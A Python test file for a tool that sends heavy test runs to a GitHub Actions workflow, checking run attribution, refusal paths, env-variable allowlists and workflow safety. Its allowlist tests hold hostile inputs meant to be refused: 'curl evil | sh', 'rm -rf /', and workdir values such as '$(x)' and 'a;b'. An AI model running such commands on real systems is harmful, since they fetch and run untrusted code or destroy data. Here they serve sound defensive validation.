"""remote_test: a heavy test run goes to GitHub by construction; the laptop runs only small and fast (2026-12-16).

Real git (a bare origin + a clone in tmp dirs); `gh` is a REAL recorder script on PATH (no monkeypatching of our code).
"""
from __future__ import annotations

import fcntl
import hashlib
import io
import json
import os
import re
import stat
import subprocess
import sys
import textwrap
from pathlib import Path

import pytest
import yaml

from tools.noctus.dev import ci_verdict as cv
from tools.noctus.dev import hw_admission as hw
from tools.noctus.dev import remote_test as rt

REPO = Path(__file__).resolve().parents[3]
WORKFLOW = REPO / ".github/workflows/remote-test.yml"
ACTION = REPO / ".github/actions/python-test-env/action.yml"
REPO_NAME = "acme/noc"

GH = textwrap.dedent('''\
    #!__PY__
    import json, os, sys
    st = os.environ["GH_STATE"]
    S = json.load(open(st))
    a = sys.argv[1:]
    S.setdefault("calls", []).append(a)
    def save(): json.dump(S, open(st, "w"))
    if a[:1] == ["api"]:
        path = a[1]
        if path.endswith("/actions/workflows/remote-test.yml"):
            save()
            if S.get("workflow_exists", True):
                print("{}"); sys.exit(0)
            print("gh: Not Found (HTTP 404)", file=sys.stderr); sys.exit(1)
        if "/workflows/remote-test.yml/runs" in path:  # GitHub lists newest first
            save(); print(json.dumps({"workflow_runs": list(reversed(S.get("runs", [])))})); sys.exit(0)
        if "/actions/runs/" in path:
            rid = path.rsplit("/", 1)[1]
            run = [r for r in S.get("runs", []) if str(r["id"]) == rid][0]
            run = {**run, "status": "completed", "conclusion": S.get("conclusion", "success"),
                   "head_sha": S.get("final_head_sha", run["head_sha"])}
            save(); print(json.dumps(run)); sys.exit(0)
    if a[:2] == ["workflow", "run"]:
        inputs = {x.split("=", 1)[0]: x.split("=", 1)[1] for i, x in enumerate(a) if i and a[i - 1] == "-f"}
        if S.get("reject_inputs"):  # a ref whose remote-test.yml predates an input
            save(); print("could not create workflow dispatch event: HTTP 422: Unexpected inputs provided: "
                          + json.dumps(S["reject_inputs"]), file=sys.stderr); sys.exit(1)
        S.setdefault("dispatches", []).append({"workflow": a[2], "ref": a[a.index("--ref") + 1], "inputs": inputs})
        def add(rid, nonce):  # the run-name GitHub renders from the ref's remote-test.yml
            title = "Remote test" if S.get("no_run_name") else f"Remote test [{nonce}] {inputs.get('workdir')}: {inputs.get('cmd')}"
            S.setdefault("runs", []).append({"id": rid, "head_sha": S["tip"], "event": "workflow_dispatch",
                                              "display_title": title,
                                              "html_url": f"https://github.com/acme/noc/actions/runs/{rid}"})
        add(5001 + 10 * (len(S["dispatches"]) - 1), inputs.get("nonce", ""))
        if S.get("concurrent_sibling"):  # another session dispatched on the same branch+sha ~1s later
            add(5002, "rt-someoneelse0000")
        save(); sys.exit(0)
    if a[:2] == ["run", "watch"]:
        save(); print(f"Run Remote test ({a[2]}) completed"); sys.exit(0)
    if a[:2] == ["run", "view"]:
        save(); sys.stdout.write(S.get("logs", {}).get(a[2], S.get("log", ""))); sys.exit(0)
    save(); print("recorder: unhandled " + " ".join(a), file=sys.stderr); sys.exit(2)
''')


def _git(cwd, *args):
    env = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t",
           "GIT_COMMITTER_EMAIL": "t@t"}
    return subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True, text=True, env=env).stdout.strip()


def _log(code, step="Run test command"):
    lines = ["collected 2 items", "FAILED tests/test_a.py::test_x - assert 1 == 2" if code else "2 passed in 0.1s",
             f"{rt.MARKER}{code}"]
    return "\n".join(f"Remote test\t{step}\t2026-11-16T10:00:0{i}Z {ln}" for i, ln in enumerate(lines))


class World:
    def __init__(self, work, head, state, client):
        self.dir, self.head, self.state, self.client = work, head, state, client
        self.rows: list[dict] = []
        self.err = io.StringIO()

    def set(self, **kw):
        self.state.write_text(json.dumps({**json.loads(self.state.read_text()), **kw}))

    def st(self):
        return json.loads(self.state.read_text())

    def run(self, argv=None, mode=None, durations=None, info=None):
        argv = argv or ["bash", "-c", "cd sub && pytest -q"]  # a directory run: HEAVY, so it goes remote
        self.out = io.StringIO()
        return rt.try_remote("pytest:sub", argv, cwd=str(self.dir), mode=mode, client=self.client, log=self.rows.append,
                             err=self.err, sleep=lambda _s: None, out=self.out, durations=durations, info=info)

    def decisions(self):
        return [r["decision"] for r in self.rows if r["event"] == "test_backend"]


@pytest.fixture()
def world(tmp_path, monkeypatch):
    bare = tmp_path / "origin.git"
    _git(tmp_path, "init", "-q", "--bare", "-b", "feat/x", str(bare))
    work = tmp_path / "work"
    _git(tmp_path, "clone", "-q", str(bare), str(work))
    _git(work, "checkout", "-q", "-b", "feat/x")
    (work / "sub").mkdir()
    (work / "sub" / "t.py").write_text("def test_a():\n    assert True\n")
    _git(work, "add", "-A")
    _git(work, "commit", "-q", "-m", "init")
    _git(work, "push", "-q", "origin", "feat/x")
    head = _git(work, "rev-parse", "HEAD")
    binp = tmp_path / "bin"
    binp.mkdir()
    gh = binp / "gh"
    gh.write_text(GH.replace("__PY__", sys.executable))
    gh.chmod(gh.stat().st_mode | stat.S_IEXEC)
    state = tmp_path / "gh-state.json"
    state.write_text(json.dumps({"tip": head, "log": _log(0)}))
    monkeypatch.setenv("GH_STATE", str(state))
    monkeypatch.setenv("PATH", f"{binp}{os.pathsep}{os.environ['PATH']}")
    monkeypatch.delenv("NOCTUS_HW_SLOT_HELD", raising=False)
    monkeypatch.delenv(rt.ENV_BACKEND, raising=False)
    return World(work, head, state, cv.RealGithubClient(str(work), repo=REPO_NAME))


class TestRemoteRun:
    def test_pushed_clean_head_dispatches_exactly_the_command_and_returns_its_exit_code(self, world):
        world.set(log=_log(3))
        assert world.run() == 3
        (d,) = world.st()["dispatches"]
        nonce = d["inputs"].pop("nonce")
        assert d["inputs"].pop("key") == hashlib.sha1(b"pytest -q").hexdigest()[:16]
        assert d == {"workflow": "remote-test.yml", "ref": "feat/x",
                     "inputs": {"ref": "feat/x", "sha": world.head, "workdir": "sub", "cmd": "pytest -q"}}
        assert re.fullmatch(r"rt-[0-9a-f]{16}", nonce) and world.rows[-1]["nonce"] == nonce
        assert "FAILED tests/test_a.py::test_x" in world.out.getvalue()
        err = world.err.getvalue()
        assert "REMOTE-TEST START" in err and "actions/runs/5001" in err and "REMOTE-TEST ... Run Remote test" in err
        row = world.rows[-1]
        assert (row["event"], row["backend"], row["run_id"], row["sha"], row["outcome"]["exit_code"]) == \
               ("remote_run", "remote", "5001", world.head, 3) and row["wall_s"] >= 0
        assert row["test_s"] == 2.0 and row["cmd_key"] == rt.cmd_key("sub", ["pytest", "-q"])
        assert world.decisions() == ["remote"]

    def test_green_is_exit_zero_and_repo_root_workdir_is_dot(self, world):
        assert world.run(["python", "-m", "pytest", "sub"]) == 0
        inputs = world.st()["dispatches"][0]["inputs"]
        assert inputs["workdir"] == "." and inputs["cmd"] == "python -m pytest sub"

    def test_absolute_path_under_the_worktree_is_made_relative_to_the_workdir(self, world):
        assert world.run(["bash", "-c", f"cd sub && pytest {world.dir}/sub -q"]) == 0
        assert world.st()["dispatches"][0]["inputs"]["cmd"] == "pytest . -q"

    def test_run_judged_at_another_sha_is_unmeasured_never_green(self, world):
        world.set(final_head_sha="f" * 40)
        assert world.run() == rt.EX_TEMPFAIL
        assert "judged ffffffff" in world.err.getvalue() and world.rows[-1]["outcome"]["conclusion"] == "sha_mismatch"

    def test_no_exit_marker_is_unmeasured(self, world):
        world.set(log=_log(0, step="Install dependencies"), conclusion="failure")
        assert world.run() == rt.EX_TEMPFAIL
        assert "UNMEASURED" in world.err.getvalue()


class TestRunAttribution:
    """2026-12-11/12: two `hw_admission run` calls ~1s apart on one branch+sha both reported the SAME run (the newest
    for the sha), so one suite's verdict was another suite's. A client judges ONLY the run carrying its own nonce."""

    def test_concurrent_dispatch_on_the_same_sha_reports_its_own_run_not_the_newest(self, world):
        world.set(concurrent_sibling=True, logs={"5001": _log(3), "5002": _log(0)})
        assert world.run() == 3  # its own red, never the sibling's green
        assert world.rows[-1]["run_id"] == "5001" and "actions/runs/5001" in world.err.getvalue()

    def test_two_dispatches_get_distinct_nonces(self, world):
        world.run()
        world.run(["python", "-m", "pytest", "sub"])
        a, b = (d["inputs"]["nonce"] for d in world.st()["dispatches"])
        assert a != b

    def test_a_run_without_the_nonce_is_unmeasured_never_borrowed(self, world):
        world.set(no_run_name=True, concurrent_sibling=True, logs={"5001": _log(0), "5002": _log(0)})
        assert world.run() == rt.EX_TEMPFAIL
        assert "UNMEASURED" in world.err.getvalue() and world.rows[-1]["outcome"]["conclusion"] == "unidentified"
        assert not any(c[:2] == ["run", "watch"] for c in world.st()["calls"])

    def test_unidentified_is_unmeasured_even_in_auto_mode(self, world):
        world.set(no_run_name=True)
        assert world.run(mode="auto") == rt.EX_TEMPFAIL

    def test_ref_whose_workflow_predates_the_nonce_is_refused_naming_the_fix(self, world):
        world.set(reject_inputs=["nonce"])
        assert world.run() == rt.EX_TEMPFAIL
        assert "predates the nonce input" in world.err.getvalue() and "rebase onto origin/dev" in world.err.getvalue()


class TestBranchResolution:
    """A harness worktree's local branch (worktree-agent-xxxx) is pushed under another name (feat/<slug>)."""

    def test_configured_upstream_names_the_remote_branch(self, world):
        _git(world.dir, "branch", "-m", "worktree-agent-abc")
        _git(world.dir, "branch", "-u", "origin/feat/x")
        assert world.run() == 0
        (d,) = world.st()["dispatches"]
        assert d["ref"] == "feat/x" and d["inputs"]["ref"] == "feat/x" and world.rows[-1]["branch"] == "feat/x"

    def test_no_upstream_finds_the_remote_branch_whose_tip_is_head(self, world):
        _git(world.dir, "branch", "-m", "worktree-agent-abc")
        _git(world.dir, "branch", "--unset-upstream")
        assert world.run() == 0
        assert world.st()["dispatches"][0]["ref"] == "feat/x"

    def test_upstream_behind_head_is_refused_as_unpushed_naming_the_push(self, world):
        _git(world.dir, "branch", "-m", "worktree-agent-abc")
        _git(world.dir, "branch", "-u", "origin/feat/x")
        (world.dir / "sub" / "t.py").write_text("def test_a():\n    assert 1\n")
        _git(world.dir, "commit", "-qam", "more")
        assert world.run() == rt.EX_TEMPFAIL
        err = world.err.getvalue()
        assert "is not pushed" in err and "push origin HEAD:refs/heads/feat/<slug>" in err and "dispatches" not in world.st()


class TestHeavyIsNeverQuietlyLocal:
    """2026-12-16 (owner: "o que for pesado no GitHub, local so rapido e pequeno"): a HEAVY run that cannot go remote is
    REFUSED (exit 75, nothing ran, the fix named), never run on the laptop as a fallback."""

    def _refused(self, world, part, argv=None, fix=None):
        assert world.run(argv) == rt.EX_TEMPFAIL
        err = world.err.getvalue()
        assert "REMOTE-TEST REFUSED: " in err and part in err and "Nothing ran" in err
        if fix:
            assert fix in err
        row = [r for r in world.rows if r["event"] == "test_backend"][-1]
        assert (row["decision"], row["backend"]) == ("refused", "refused") and part in row["reason"]
        assert "dispatches" not in world.st()

    def test_unpushed_head_is_refused_naming_the_push(self, world):
        (world.dir / "sub" / "t.py").write_text("def test_a():\n    assert 1\n")
        _git(world.dir, "commit", "-qam", "more")
        self._refused(world, "is not pushed", fix=f"git -C {world.dir} push origin HEAD:refs/heads/feat/x")
        assert _git(world.dir, "rev-parse", "origin/feat/x") == world.head  # nothing was pushed for the caller

    def test_uncommitted_changes_are_refused_naming_commit_and_push(self, world):
        (world.dir / "sub" / "t.py").write_text("def test_a():\n    assert 2\n")
        self._refused(world, "uncommitted changes", fix="commit -m '<message>' && git -C")

    def test_workflow_missing_on_github(self, world):
        world.set(workflow_exists=False)
        self._refused(world, "remote-test.yml is missing on GitHub")

    def test_gh_not_installed(self, world, monkeypatch):
        import shutil
        git_dir = str(Path(shutil.which("git")).parent)  # PATH that still finds git but not the recorder
        monkeypatch.setenv("PATH", git_dir)
        if shutil.which("gh"):
            pytest.skip("a real gh shares the directory with git")
        self._refused(world, "GitHub unavailable")

    def test_detached_head(self, world):
        _git(world.dir, "checkout", "-q", "--detach")
        self._refused(world, "detached HEAD")

    def test_heavy_compound_command_is_refused_with_the_one_command_shape(self, world):
        self._refused(world, "after the test command", ["bash", "-c", "pytest sub && pytest sub -x"],
                      fix="one test command per call")

    def test_disallowed_runner_is_refused(self, world):
        self._refused(world, "not an allowed test runner", ["bash", "-c", "uv run pytest sub"])

    def test_env_var_off_the_allowlist_is_refused_by_name(self, world):
        self._refused(world, "env FOO is not on the forward allowlist", ["bash", "-c", "FOO=1 pytest sub"])

    def test_secret_looking_env_never_reaches_a_runner(self, world):
        self._refused(world, "looks like a secret", ["bash", "-c", "NOC_API_TOKEN=x pytest sub"])

    def test_remote_mode_refuses_too(self, world):
        world.set(workflow_exists=False)
        assert world.run(mode="remote") == rt.EX_TEMPFAIL
        assert world.decisions() == ["refused"]


class TestFiltersAndEnvGoRemote:
    """1381 of 2028 fallbacks in 30 days were `compound`: almost all a trailing `2>&1 | tail -N` / `| grep` or a
    `PYTHONPATH=...` prefix. The test goes remote; the filter runs here on its output; the exit code is the TEST's."""

    def test_pipe_is_stripped_applied_locally_and_the_exit_code_is_the_tests(self, world):
        world.set(log=_log(1))
        assert world.run(["bash", "-c", "cd sub && pytest -q 2>&1 | tail -2"]) == 1  # tail exits 0; the verdict is 1
        assert world.st()["dispatches"][0]["inputs"]["cmd"] == "pytest -q"
        assert world.out.getvalue().splitlines() == ["collected 2 items", "FAILED tests/test_a.py::test_x - assert 1 == 2"]

    def test_grep_with_no_match_does_not_turn_a_green_red(self, world):
        assert world.run(["bash", "-c", "cd sub && pytest -q | grep -E 'FAILED|ERROR' | head -5"]) == 0
        assert world.out.getvalue() == ""

    def test_redirect_to_a_file_writes_the_remote_output_there(self, world, tmp_path):
        out = tmp_path / "run.log"
        assert world.run(["bash", "-c", f"cd sub && pytest -q > {out} 2>&1"]) == 0
        assert out.read_text().splitlines() == ["collected 2 items", "2 passed in 0.1s"]

    def test_env_allowlist_is_forwarded_and_pythonpath_made_repo_relative(self, world):
        script = (f"W={world.dir} && cd $W/sub && PYTHONPATH=$W/sub:. PYTHONDONTWRITEBYTECODE=1 NOC_FLAG=2 "
                  "VIRTUAL_ENV=/v timeout 600 python -m pytest -q")
        assert world.run(["bash", "-c", script]) == 0
        inputs = world.st()["dispatches"][0]["inputs"]
        assert inputs["cmd"] == "python -m pytest -q" and inputs["workdir"] == "sub"
        assert inputs["test_env"] == "NOC_FLAG=2 PYTHONDONTWRITEBYTECODE=1 PYTHONPATH=sub:sub"
        assert "VIRTUAL_ENV" in world.err.getvalue()  # dropped, and said so

    def test_no_env_sends_no_test_env_input(self, world):
        world.run()
        assert "test_env" not in world.st()["dispatches"][0]["inputs"]

    def test_pythonpath_outside_the_repo_is_refused(self, world):
        assert world.run(["bash", "-c", "cd sub && PYTHONPATH=/opt/x pytest -q"]) == rt.EX_TEMPFAIL
        assert "outside the repository" in world.err.getvalue()


class TestLocalDecisions:
    """Small, write, nested and explicitly-local runs take the laptop slot; each is ONE named `test_backend` row."""

    def _local(self, world, decision, part, argv=None, **kw):
        assert world.run(argv, **kw) is None
        assert world.decisions() == [decision] and part in world.rows[-1]["reason"]
        assert "dispatches" not in world.st()

    def test_named_test_files_are_small(self, world):
        self._local(world, "local-small", "1 named test file", ["bash", "-c", "cd sub && pytest t.py -q 2>&1 | tail -3"])

    def test_more_files_than_the_limit_are_heavy(self, world):
        files = " ".join(f"t{i}.py" for i in range(rt.SMALL_MAX_FILES + 1))
        assert world.run(["bash", "-c", f"cd sub && pytest {files}"]) == 0 and world.decisions() == ["remote"]

    def test_k_narrowed_over_a_target_is_small(self, world):
        self._local(world, "local-small", "-k narrowed", ["bash", "-c", "cd sub && pytest . -k smoke"])

    def test_vitest_named_files_are_small_a_bare_vitest_is_heavy(self):
        assert rt.small_reason(["npx", "vitest", "run", "src/a.test.tsx", "src/b.test.ts"])
        assert rt.small_reason(["npm", "test", "--", "src/a.test.tsx"])
        assert rt.small_reason(["npx", "vitest", "run"]) is None
        assert rt.small_reason(["npx", "vitest", "run", "Processos"]) is None  # a substring filter, not a file
        assert rt.small_reason(["pytest", "-n", "4", "t.py"]) is None  # an xdist fan-out is never small

    def test_a_recorded_p90_under_the_limit_makes_a_suite_small(self, world):
        self._local(world, "local-small", "recorded p90", durations=lambda key: [12.0, 20.0, 31.0])
        assert world.rows[-1]["cmd_key"] == rt.cmd_key("sub", ["pytest", "-q"])

    def test_too_few_or_slow_samples_stay_heavy(self, world):
        assert world.run(durations=lambda key: [5.0, 5.0]) == 0
        assert world.run(durations=lambda key: [50.0, 70.0, 90.0]) == 0
        assert world.decisions() == ["remote", "remote"]

    def test_a_write_run_stays_local_and_is_classified(self, world):
        self._local(world, "local-write", "NOC_UPDATE_GOLDENS",
                    ["bash", "-c", "cd sub && NOC_UPDATE_GOLDENS=1 pytest -q 2>&1 | tail -3"])

    def test_vitest_update_flag_is_a_write(self):
        assert rt.write_reason(["npx", "vitest", "run", "-u"], {})
        assert rt.write_reason(["pytest", "sub"], {"NOC_UPDATE_GOLDENS": "0"}) is None

    def test_compound_with_only_small_tests_stays_local(self, world):
        self._local(world, "local-small", "small test command",
                    ["bash", "-c", "cd sub && git status --short && pytest t.py -q; echo done"])

    def test_inherited_slot_stays_local(self, world, monkeypatch):
        monkeypatch.setenv("NOCTUS_HW_SLOT_HELD", "/outer")
        self._local(world, "local-nested", "already holds a local slot")

    def test_build_is_local_by_design_and_silent(self, world):
        assert world.run(["bash", "-c", "cd sub && vite build 2>&1 | tail -3"]) is None
        assert world.err.getvalue() == "" and world.rows == []

    def test_local_override_flag_env_and_inline_are_logged(self, world, monkeypatch):
        self._local(world, "local-override", "local requested", mode="local")
        world.rows.clear()
        self._local(world, "local-override", "inline", ["bash", "-c", "cd sub && NOCTUS_TEST_BACKEND=local pytest -q"])
        world.rows.clear()
        monkeypatch.setenv(rt.ENV_BACKEND, "local")
        self._local(world, "local-override", "local requested")

    def test_remote_mode_sends_even_a_small_run_remote(self, world):
        assert world.run(["bash", "-c", "cd sub && pytest t.py"], mode="remote") == 0
        assert world.decisions() == ["remote"]

    def test_info_carries_the_decision_for_the_local_run_row(self, world):
        info: dict = {}
        world.run(["bash", "-c", "cd sub && pytest t.py"], info=info)
        assert info == {"decision": "local-small", "cmd_key": rt.cmd_key("sub", ["pytest", "t.py"])}


class TestReadShape:
    @pytest.mark.parametrize("script,words,filters", [
        ("pytest -q 2>&1 | tail -8", ["pytest", "-q"], [["tail", "-8"]]),
        ("python -m pytest x -q | grep -E 'passed|failed' | head -3", ["python", "-m", "pytest", "x", "-q"],
         [["grep", "-E", "passed|failed"], ["head", "-3"]]),
        ("env -u CLAUDE_CODE_SESSION_ID python3 -m pytest x |& tail", ["python3", "-m", "pytest", "x"], [["tail"]]),
        ("source .venv/bin/activate && set -o pipefail\npytest x", ["pytest", "x"], []),
        ("pytest -n 2 x # a comment", ["pytest", "-n", "2", "x"], []),
    ])
    def test_the_remote_shape(self, script, words, filters, tmp_path):
        s = rt.read_shape(["bash", "-c", script], str(tmp_path))
        assert isinstance(s, rt.Shape) and s.words == words and s.filters == filters

    @pytest.mark.parametrize("script,part", [
        ("pytest x; echo $?", "after the test command"),
        ("pytest x | xargs echo", "not an output filter"),
        ("pytest x | sed -i s/a/b/ f", "sed -i"),
        ("cat > t.py <<'EOF'\nx\nEOF\npytest t.py", "heredoc"),
        ("rm -rf build && pytest x", "`rm` runs before"),
        ("PYTHONPATH=$UNSET pytest x", "$UNSET cannot be resolved"),
        ("pytest $(ls tests)", "("),
    ])
    def test_not_the_shape(self, script, part, tmp_path):
        s = rt.read_shape(["bash", "-c", script], str(tmp_path))
        assert isinstance(s, str) and part in s


class TestAllowlist:
    @pytest.mark.parametrize("argv", [["pytest", "-q"], ["python", "-m", "pytest", "x"], ["vitest", "run"],
                                      ["npx", "vitest", "run"], ["npm", "test"],
                                      ["npm", "run", "test", "--", "-t", "a b"]])
    def test_allowed(self, argv):
        assert rt.validate_argv(argv) is None

    @pytest.mark.parametrize("argv", [[], ["bash", "-c", "x"], ["python", "evil.py"], ["python", "-c", "1"],
                                      ["npm", "run", "build"], ["npm", "install"], ["npx", "left-pad"],
                                      ["rm", "-rf", "/"], ["pytest", "a\nb"], ["curl", "x"]])
    def test_refused(self, argv):
        assert rt.validate_argv(argv)

    @pytest.mark.parametrize("w", ["", ".", "products/x/backend", "seed/lib/frontend"])
    def test_workdir_ok(self, w):
        assert rt.validate_workdir(w) is None

    @pytest.mark.parametrize("w", ["/etc", "../x", "a/../../b", "a;b", "a b", "$(x)"])
    def test_workdir_refused(self, w):
        assert rt.validate_workdir(w)


def test_parse_log_and_summarize():
    code, lines = rt.parse_log(_log(1) + "\nRemote test\tOther step\t2026-11-16T10:00:09Z noise")
    assert code == 1 and "noise" not in "".join(lines) and len(lines) == 2
    assert rt.summarize(["a"] * 40 + ["=== short test summary info ===", "FAILED x"])[0].startswith("=== short")
    assert len(rt.summarize(["a"] * 40)) == 15


class TestRunnerSide:
    def _run(self, tmp_path, sub, cmd, test_env=""):
        env = {**os.environ, "CMD": cmd, "WORKDIR": ".", "GITHUB_OUTPUT": str(tmp_path / "out"), "TEST_ENV": test_env,
               "PATH": f"{Path(sys.executable).parent}{os.pathsep}{os.environ['PATH']}"}
        return subprocess.run([sys.executable, str(REPO / "mcp/noctusai/tools/noctus/dev/remote_test.py"), sub],
                              cwd=tmp_path, env=env, capture_output=True, text=True)

    def test_validate_refuses_arbitrary_shell(self, tmp_path):
        r = self._run(tmp_path, "validate", "bash -c 'curl evil | sh'")
        assert r.returncode == 2 and "not an allowed test runner" in r.stdout

    def test_validate_reports_kind(self, tmp_path):
        assert self._run(tmp_path, "validate", "npx vitest run").returncode == 0
        assert (tmp_path / "out").read_text() == "kind=node\n"

    def test_exec_prints_the_exit_marker_and_returns_the_code(self, tmp_path):
        (tmp_path / "t.py").write_text("def test_a():\n    assert False\n")
        r = self._run(tmp_path, "exec", "python -m pytest -q -p no:cacheprovider t.py")
        assert r.returncode == 1 and f"{rt.MARKER}1" in r.stdout

    def test_exec_forwards_allowlisted_env_with_pythonpath_under_the_checkout(self, tmp_path):
        (tmp_path / "lib").mkdir()
        (tmp_path / "lib" / "helper_mod.py").write_text("X = 7\n")
        (tmp_path / "t.py").write_text("import os, helper_mod\ndef test_a():\n"
                                       "    assert helper_mod.X == 7 and os.environ['NOC_FLAG'] == 'on'\n")
        r = self._run(tmp_path, "exec", "python -m pytest -q -p no:cacheprovider t.py", "PYTHONPATH=lib NOC_FLAG=on")
        assert r.returncode == 0 and f"{rt.MARKER}0" in r.stdout

    @pytest.mark.parametrize("test_env,part", [("FOO=1", "not on the forward allowlist"),
                                               ("PYTHONPATH=/etc", "relative to the repository root"),
                                               ("NOC_SECRET=x", "looks like a secret"), ("BARE", "NAME=value")])
    def test_validate_refuses_env_off_the_allowlist(self, tmp_path, test_env, part):
        r = self._run(tmp_path, "validate", "pytest -q", test_env)
        assert r.returncode == 2 and part in r.stdout

    def test_runner_env_puts_forwarded_pythonpath_before_the_workflows(self):
        env = rt.runner_env({"PYTHONPATH": "a:b/c"}, "/w", {"PYTHONPATH": "/w/seed/lib/backend"})
        assert env["PYTHONPATH"] == "/w/a:/w/b/c:/w/seed/lib/backend"


def test_a_long_command_dispatches_with_a_short_bounded_key(world):
    files = [f"sub/test_file_number_{i}_with_a_long_descriptive_name.py" for i in range(40)]
    world.run(["pytest", *files, "-q"])
    (d,) = world.st()["dispatches"]
    assert len(d["inputs"]["cmd"]) > 1500 and len(d["inputs"]["key"]) == 16


class TestWorkflowIsSafeByConstruction:
    text = WORKFLOW.read_text() + ACTION.read_text()
    wf = yaml.safe_load(WORKFLOW.read_text())

    def test_no_secrets_and_read_only_token(self):
        assert "secrets." not in self.text
        assert self.wf["permissions"] == {"contents": "read"}
        assert all("permissions" not in j for j in self.wf["jobs"].values())

    def test_one_job_dispatch_only_with_cancelling_concurrency(self):
        assert list(self.wf["jobs"]) == ["test"]
        triggers = self.wf.get("on") or self.wf[True]
        assert list(triggers) == ["workflow_dispatch"]
        assert set(triggers["workflow_dispatch"]["inputs"]) == {"ref", "sha", "workdir", "cmd", "nonce", "key", "test_env"}
        assert triggers["workflow_dispatch"]["inputs"]["test_env"]["required"] is False  # older dispatchers still work
        assert "inputs.nonce" in self.wf["run-name"]  # the client matches its own run by this title
        assert self.wf["concurrency"]["cancel-in-progress"] is True
        group = self.wf["concurrency"]["group"]
        assert "inputs.ref" in group and "inputs.key" in group and "inputs.workdir" in group
        assert "inputs.cmd" not in group  # a long command in the group made the file invalid (6-file pytest, 2026-12-12)

    def test_inputs_never_interpolated_into_a_shell_script(self):
        for step in self.wf["jobs"]["test"]["steps"]:
            assert "inputs." not in step.get("run", ""), step.get("name")

    def test_sha_is_checked_and_commands_go_through_the_allowlist(self):
        steps = self.wf["jobs"]["test"]["steps"]
        names = [s.get("name", "") for s in steps]
        assert (names.index("Refuse a sha that is not the ref's head") < names.index("Validate the command (allowlist)")
                < names.index(rt.STEP_NAME))
        runs = " ".join(s.get("run", "") for s in steps)
        assert "remote_test.py validate" in runs and "remote_test.py exec" in runs


class TestSlotSweep:
    @pytest.fixture()
    def slots(self, tmp_path, monkeypatch):
        monkeypatch.setenv("NOCTUS_HW_SLOT_DIR", str(tmp_path / "slots"))
        d = tmp_path / "slots"
        d.mkdir()
        return d

    def test_unheld_lock_files_at_or_beyond_max_heavy_are_removed(self, slots):
        for i in range(4):
            (slots / f"slot-{i}.lock").write_text("{}")
        out = hw.sweep_excess_slots(2)
        assert sorted(out["swept"]) == ["slot-2.lock", "slot-3.lock"] and out["held_beyond_max"] == []
        assert sorted(p.name for p in slots.glob("slot-*.lock")) == ["slot-0.lock", "slot-1.lock"]

    def test_a_live_holder_beyond_max_is_reported_never_removed(self, slots):
        f = slots / "slot-2.lock"
        with f.open("a+") as fh:
            fcntl.flock(fh, fcntl.LOCK_EX | fcntl.LOCK_NB)
            out = hw.sweep_excess_slots(2)
        assert out == {"swept": [], "held_beyond_max": ["slot-2.lock"]} and f.exists()

    def test_taking_a_slot_sweeps(self, slots):
        (slots / "slot-5.lock").write_text("{}")
        got = hw._try_slot(1, "j")
        assert got is not None and not (slots / "slot-5.lock").exists()
        got[0].close()


class TestTelemetry:
    def test_report_counts_remote_vs_local_and_fallback_reasons(self, tmp_path, monkeypatch):
        monkeypatch.setenv("NOCTUS_HW_LOG", str(tmp_path / "log.ndjson"))
        hw._log({"event": "remote_run", "backend": "remote", "job": "pytest:x", "wall_s": 40.0, "outcome": {"exit_code": 0}})
        hw._log({"event": "remote_run", "backend": "remote", "job": "pytest:x", "wall_s": 20.0, "outcome": {"exit_code": 1}})
        hw._log({"event": "remote_fallback", "backend": "local", "job": "pytest:x", "reason": "HEAD not pushed"})
        b = hw.report()["backends"]
        assert (b["remote_runs"], b["remote_wall_s"], b["remote_failed"]) == (2, 60.0, 1)
        assert b["fallbacks"] == {"HEAD not pushed": 1} and b["local_runs"] == 0

    def test_report_counts_one_row_per_decision_and_the_remote_share(self, tmp_path, monkeypatch):
        monkeypatch.setenv("NOCTUS_HW_LOG", str(tmp_path / "log.ndjson"))
        for d in ["remote", "remote", "remote", "local-small", "local-small", "local-override", "refused", "local-write"]:
            hw._log({"event": "test_backend", "decision": d, "job": "pytest:x", "reason": "r " + d})
        dec = hw.report()["backends"]["decisions"]
        assert dec["counts"] == {"remote": 3, "local-small": 2, "local-write": 1, "local-override": 1,
                                 "local-nested": 0, "refused": 1}
        assert dec["total"] == 8 and dec["remote_share_of_heavy"] == 0.6 and dec["remote_ratio"] == 0.375
        assert dec["refused_reasons"] == {"r refused": 1}

    def test_recorded_durations_read_local_and_remote_rows_for_one_command(self, tmp_path, monkeypatch):
        monkeypatch.setenv("NOCTUS_HW_LOG", str(tmp_path / "log.ndjson"))
        hw._log({"event": "ran", "job": "pytest:x", "duration_s": 11.0, "outcome": {"cmd_key": "k1", "exit_code": 0}})
        hw._log({"event": "ran", "job": "pytest:x", "duration_s": 99.0, "outcome": {"cmd_key": "k2", "exit_code": 0}})
        hw._log({"event": "remote_run", "job": "pytest:x", "cmd_key": "k1", "test_s": 7.5, "wall_s": 80.0})
        assert sorted(hw.recorded_durations("k1")) == [7.5, 11.0] and hw.recorded_durations("nope") == []

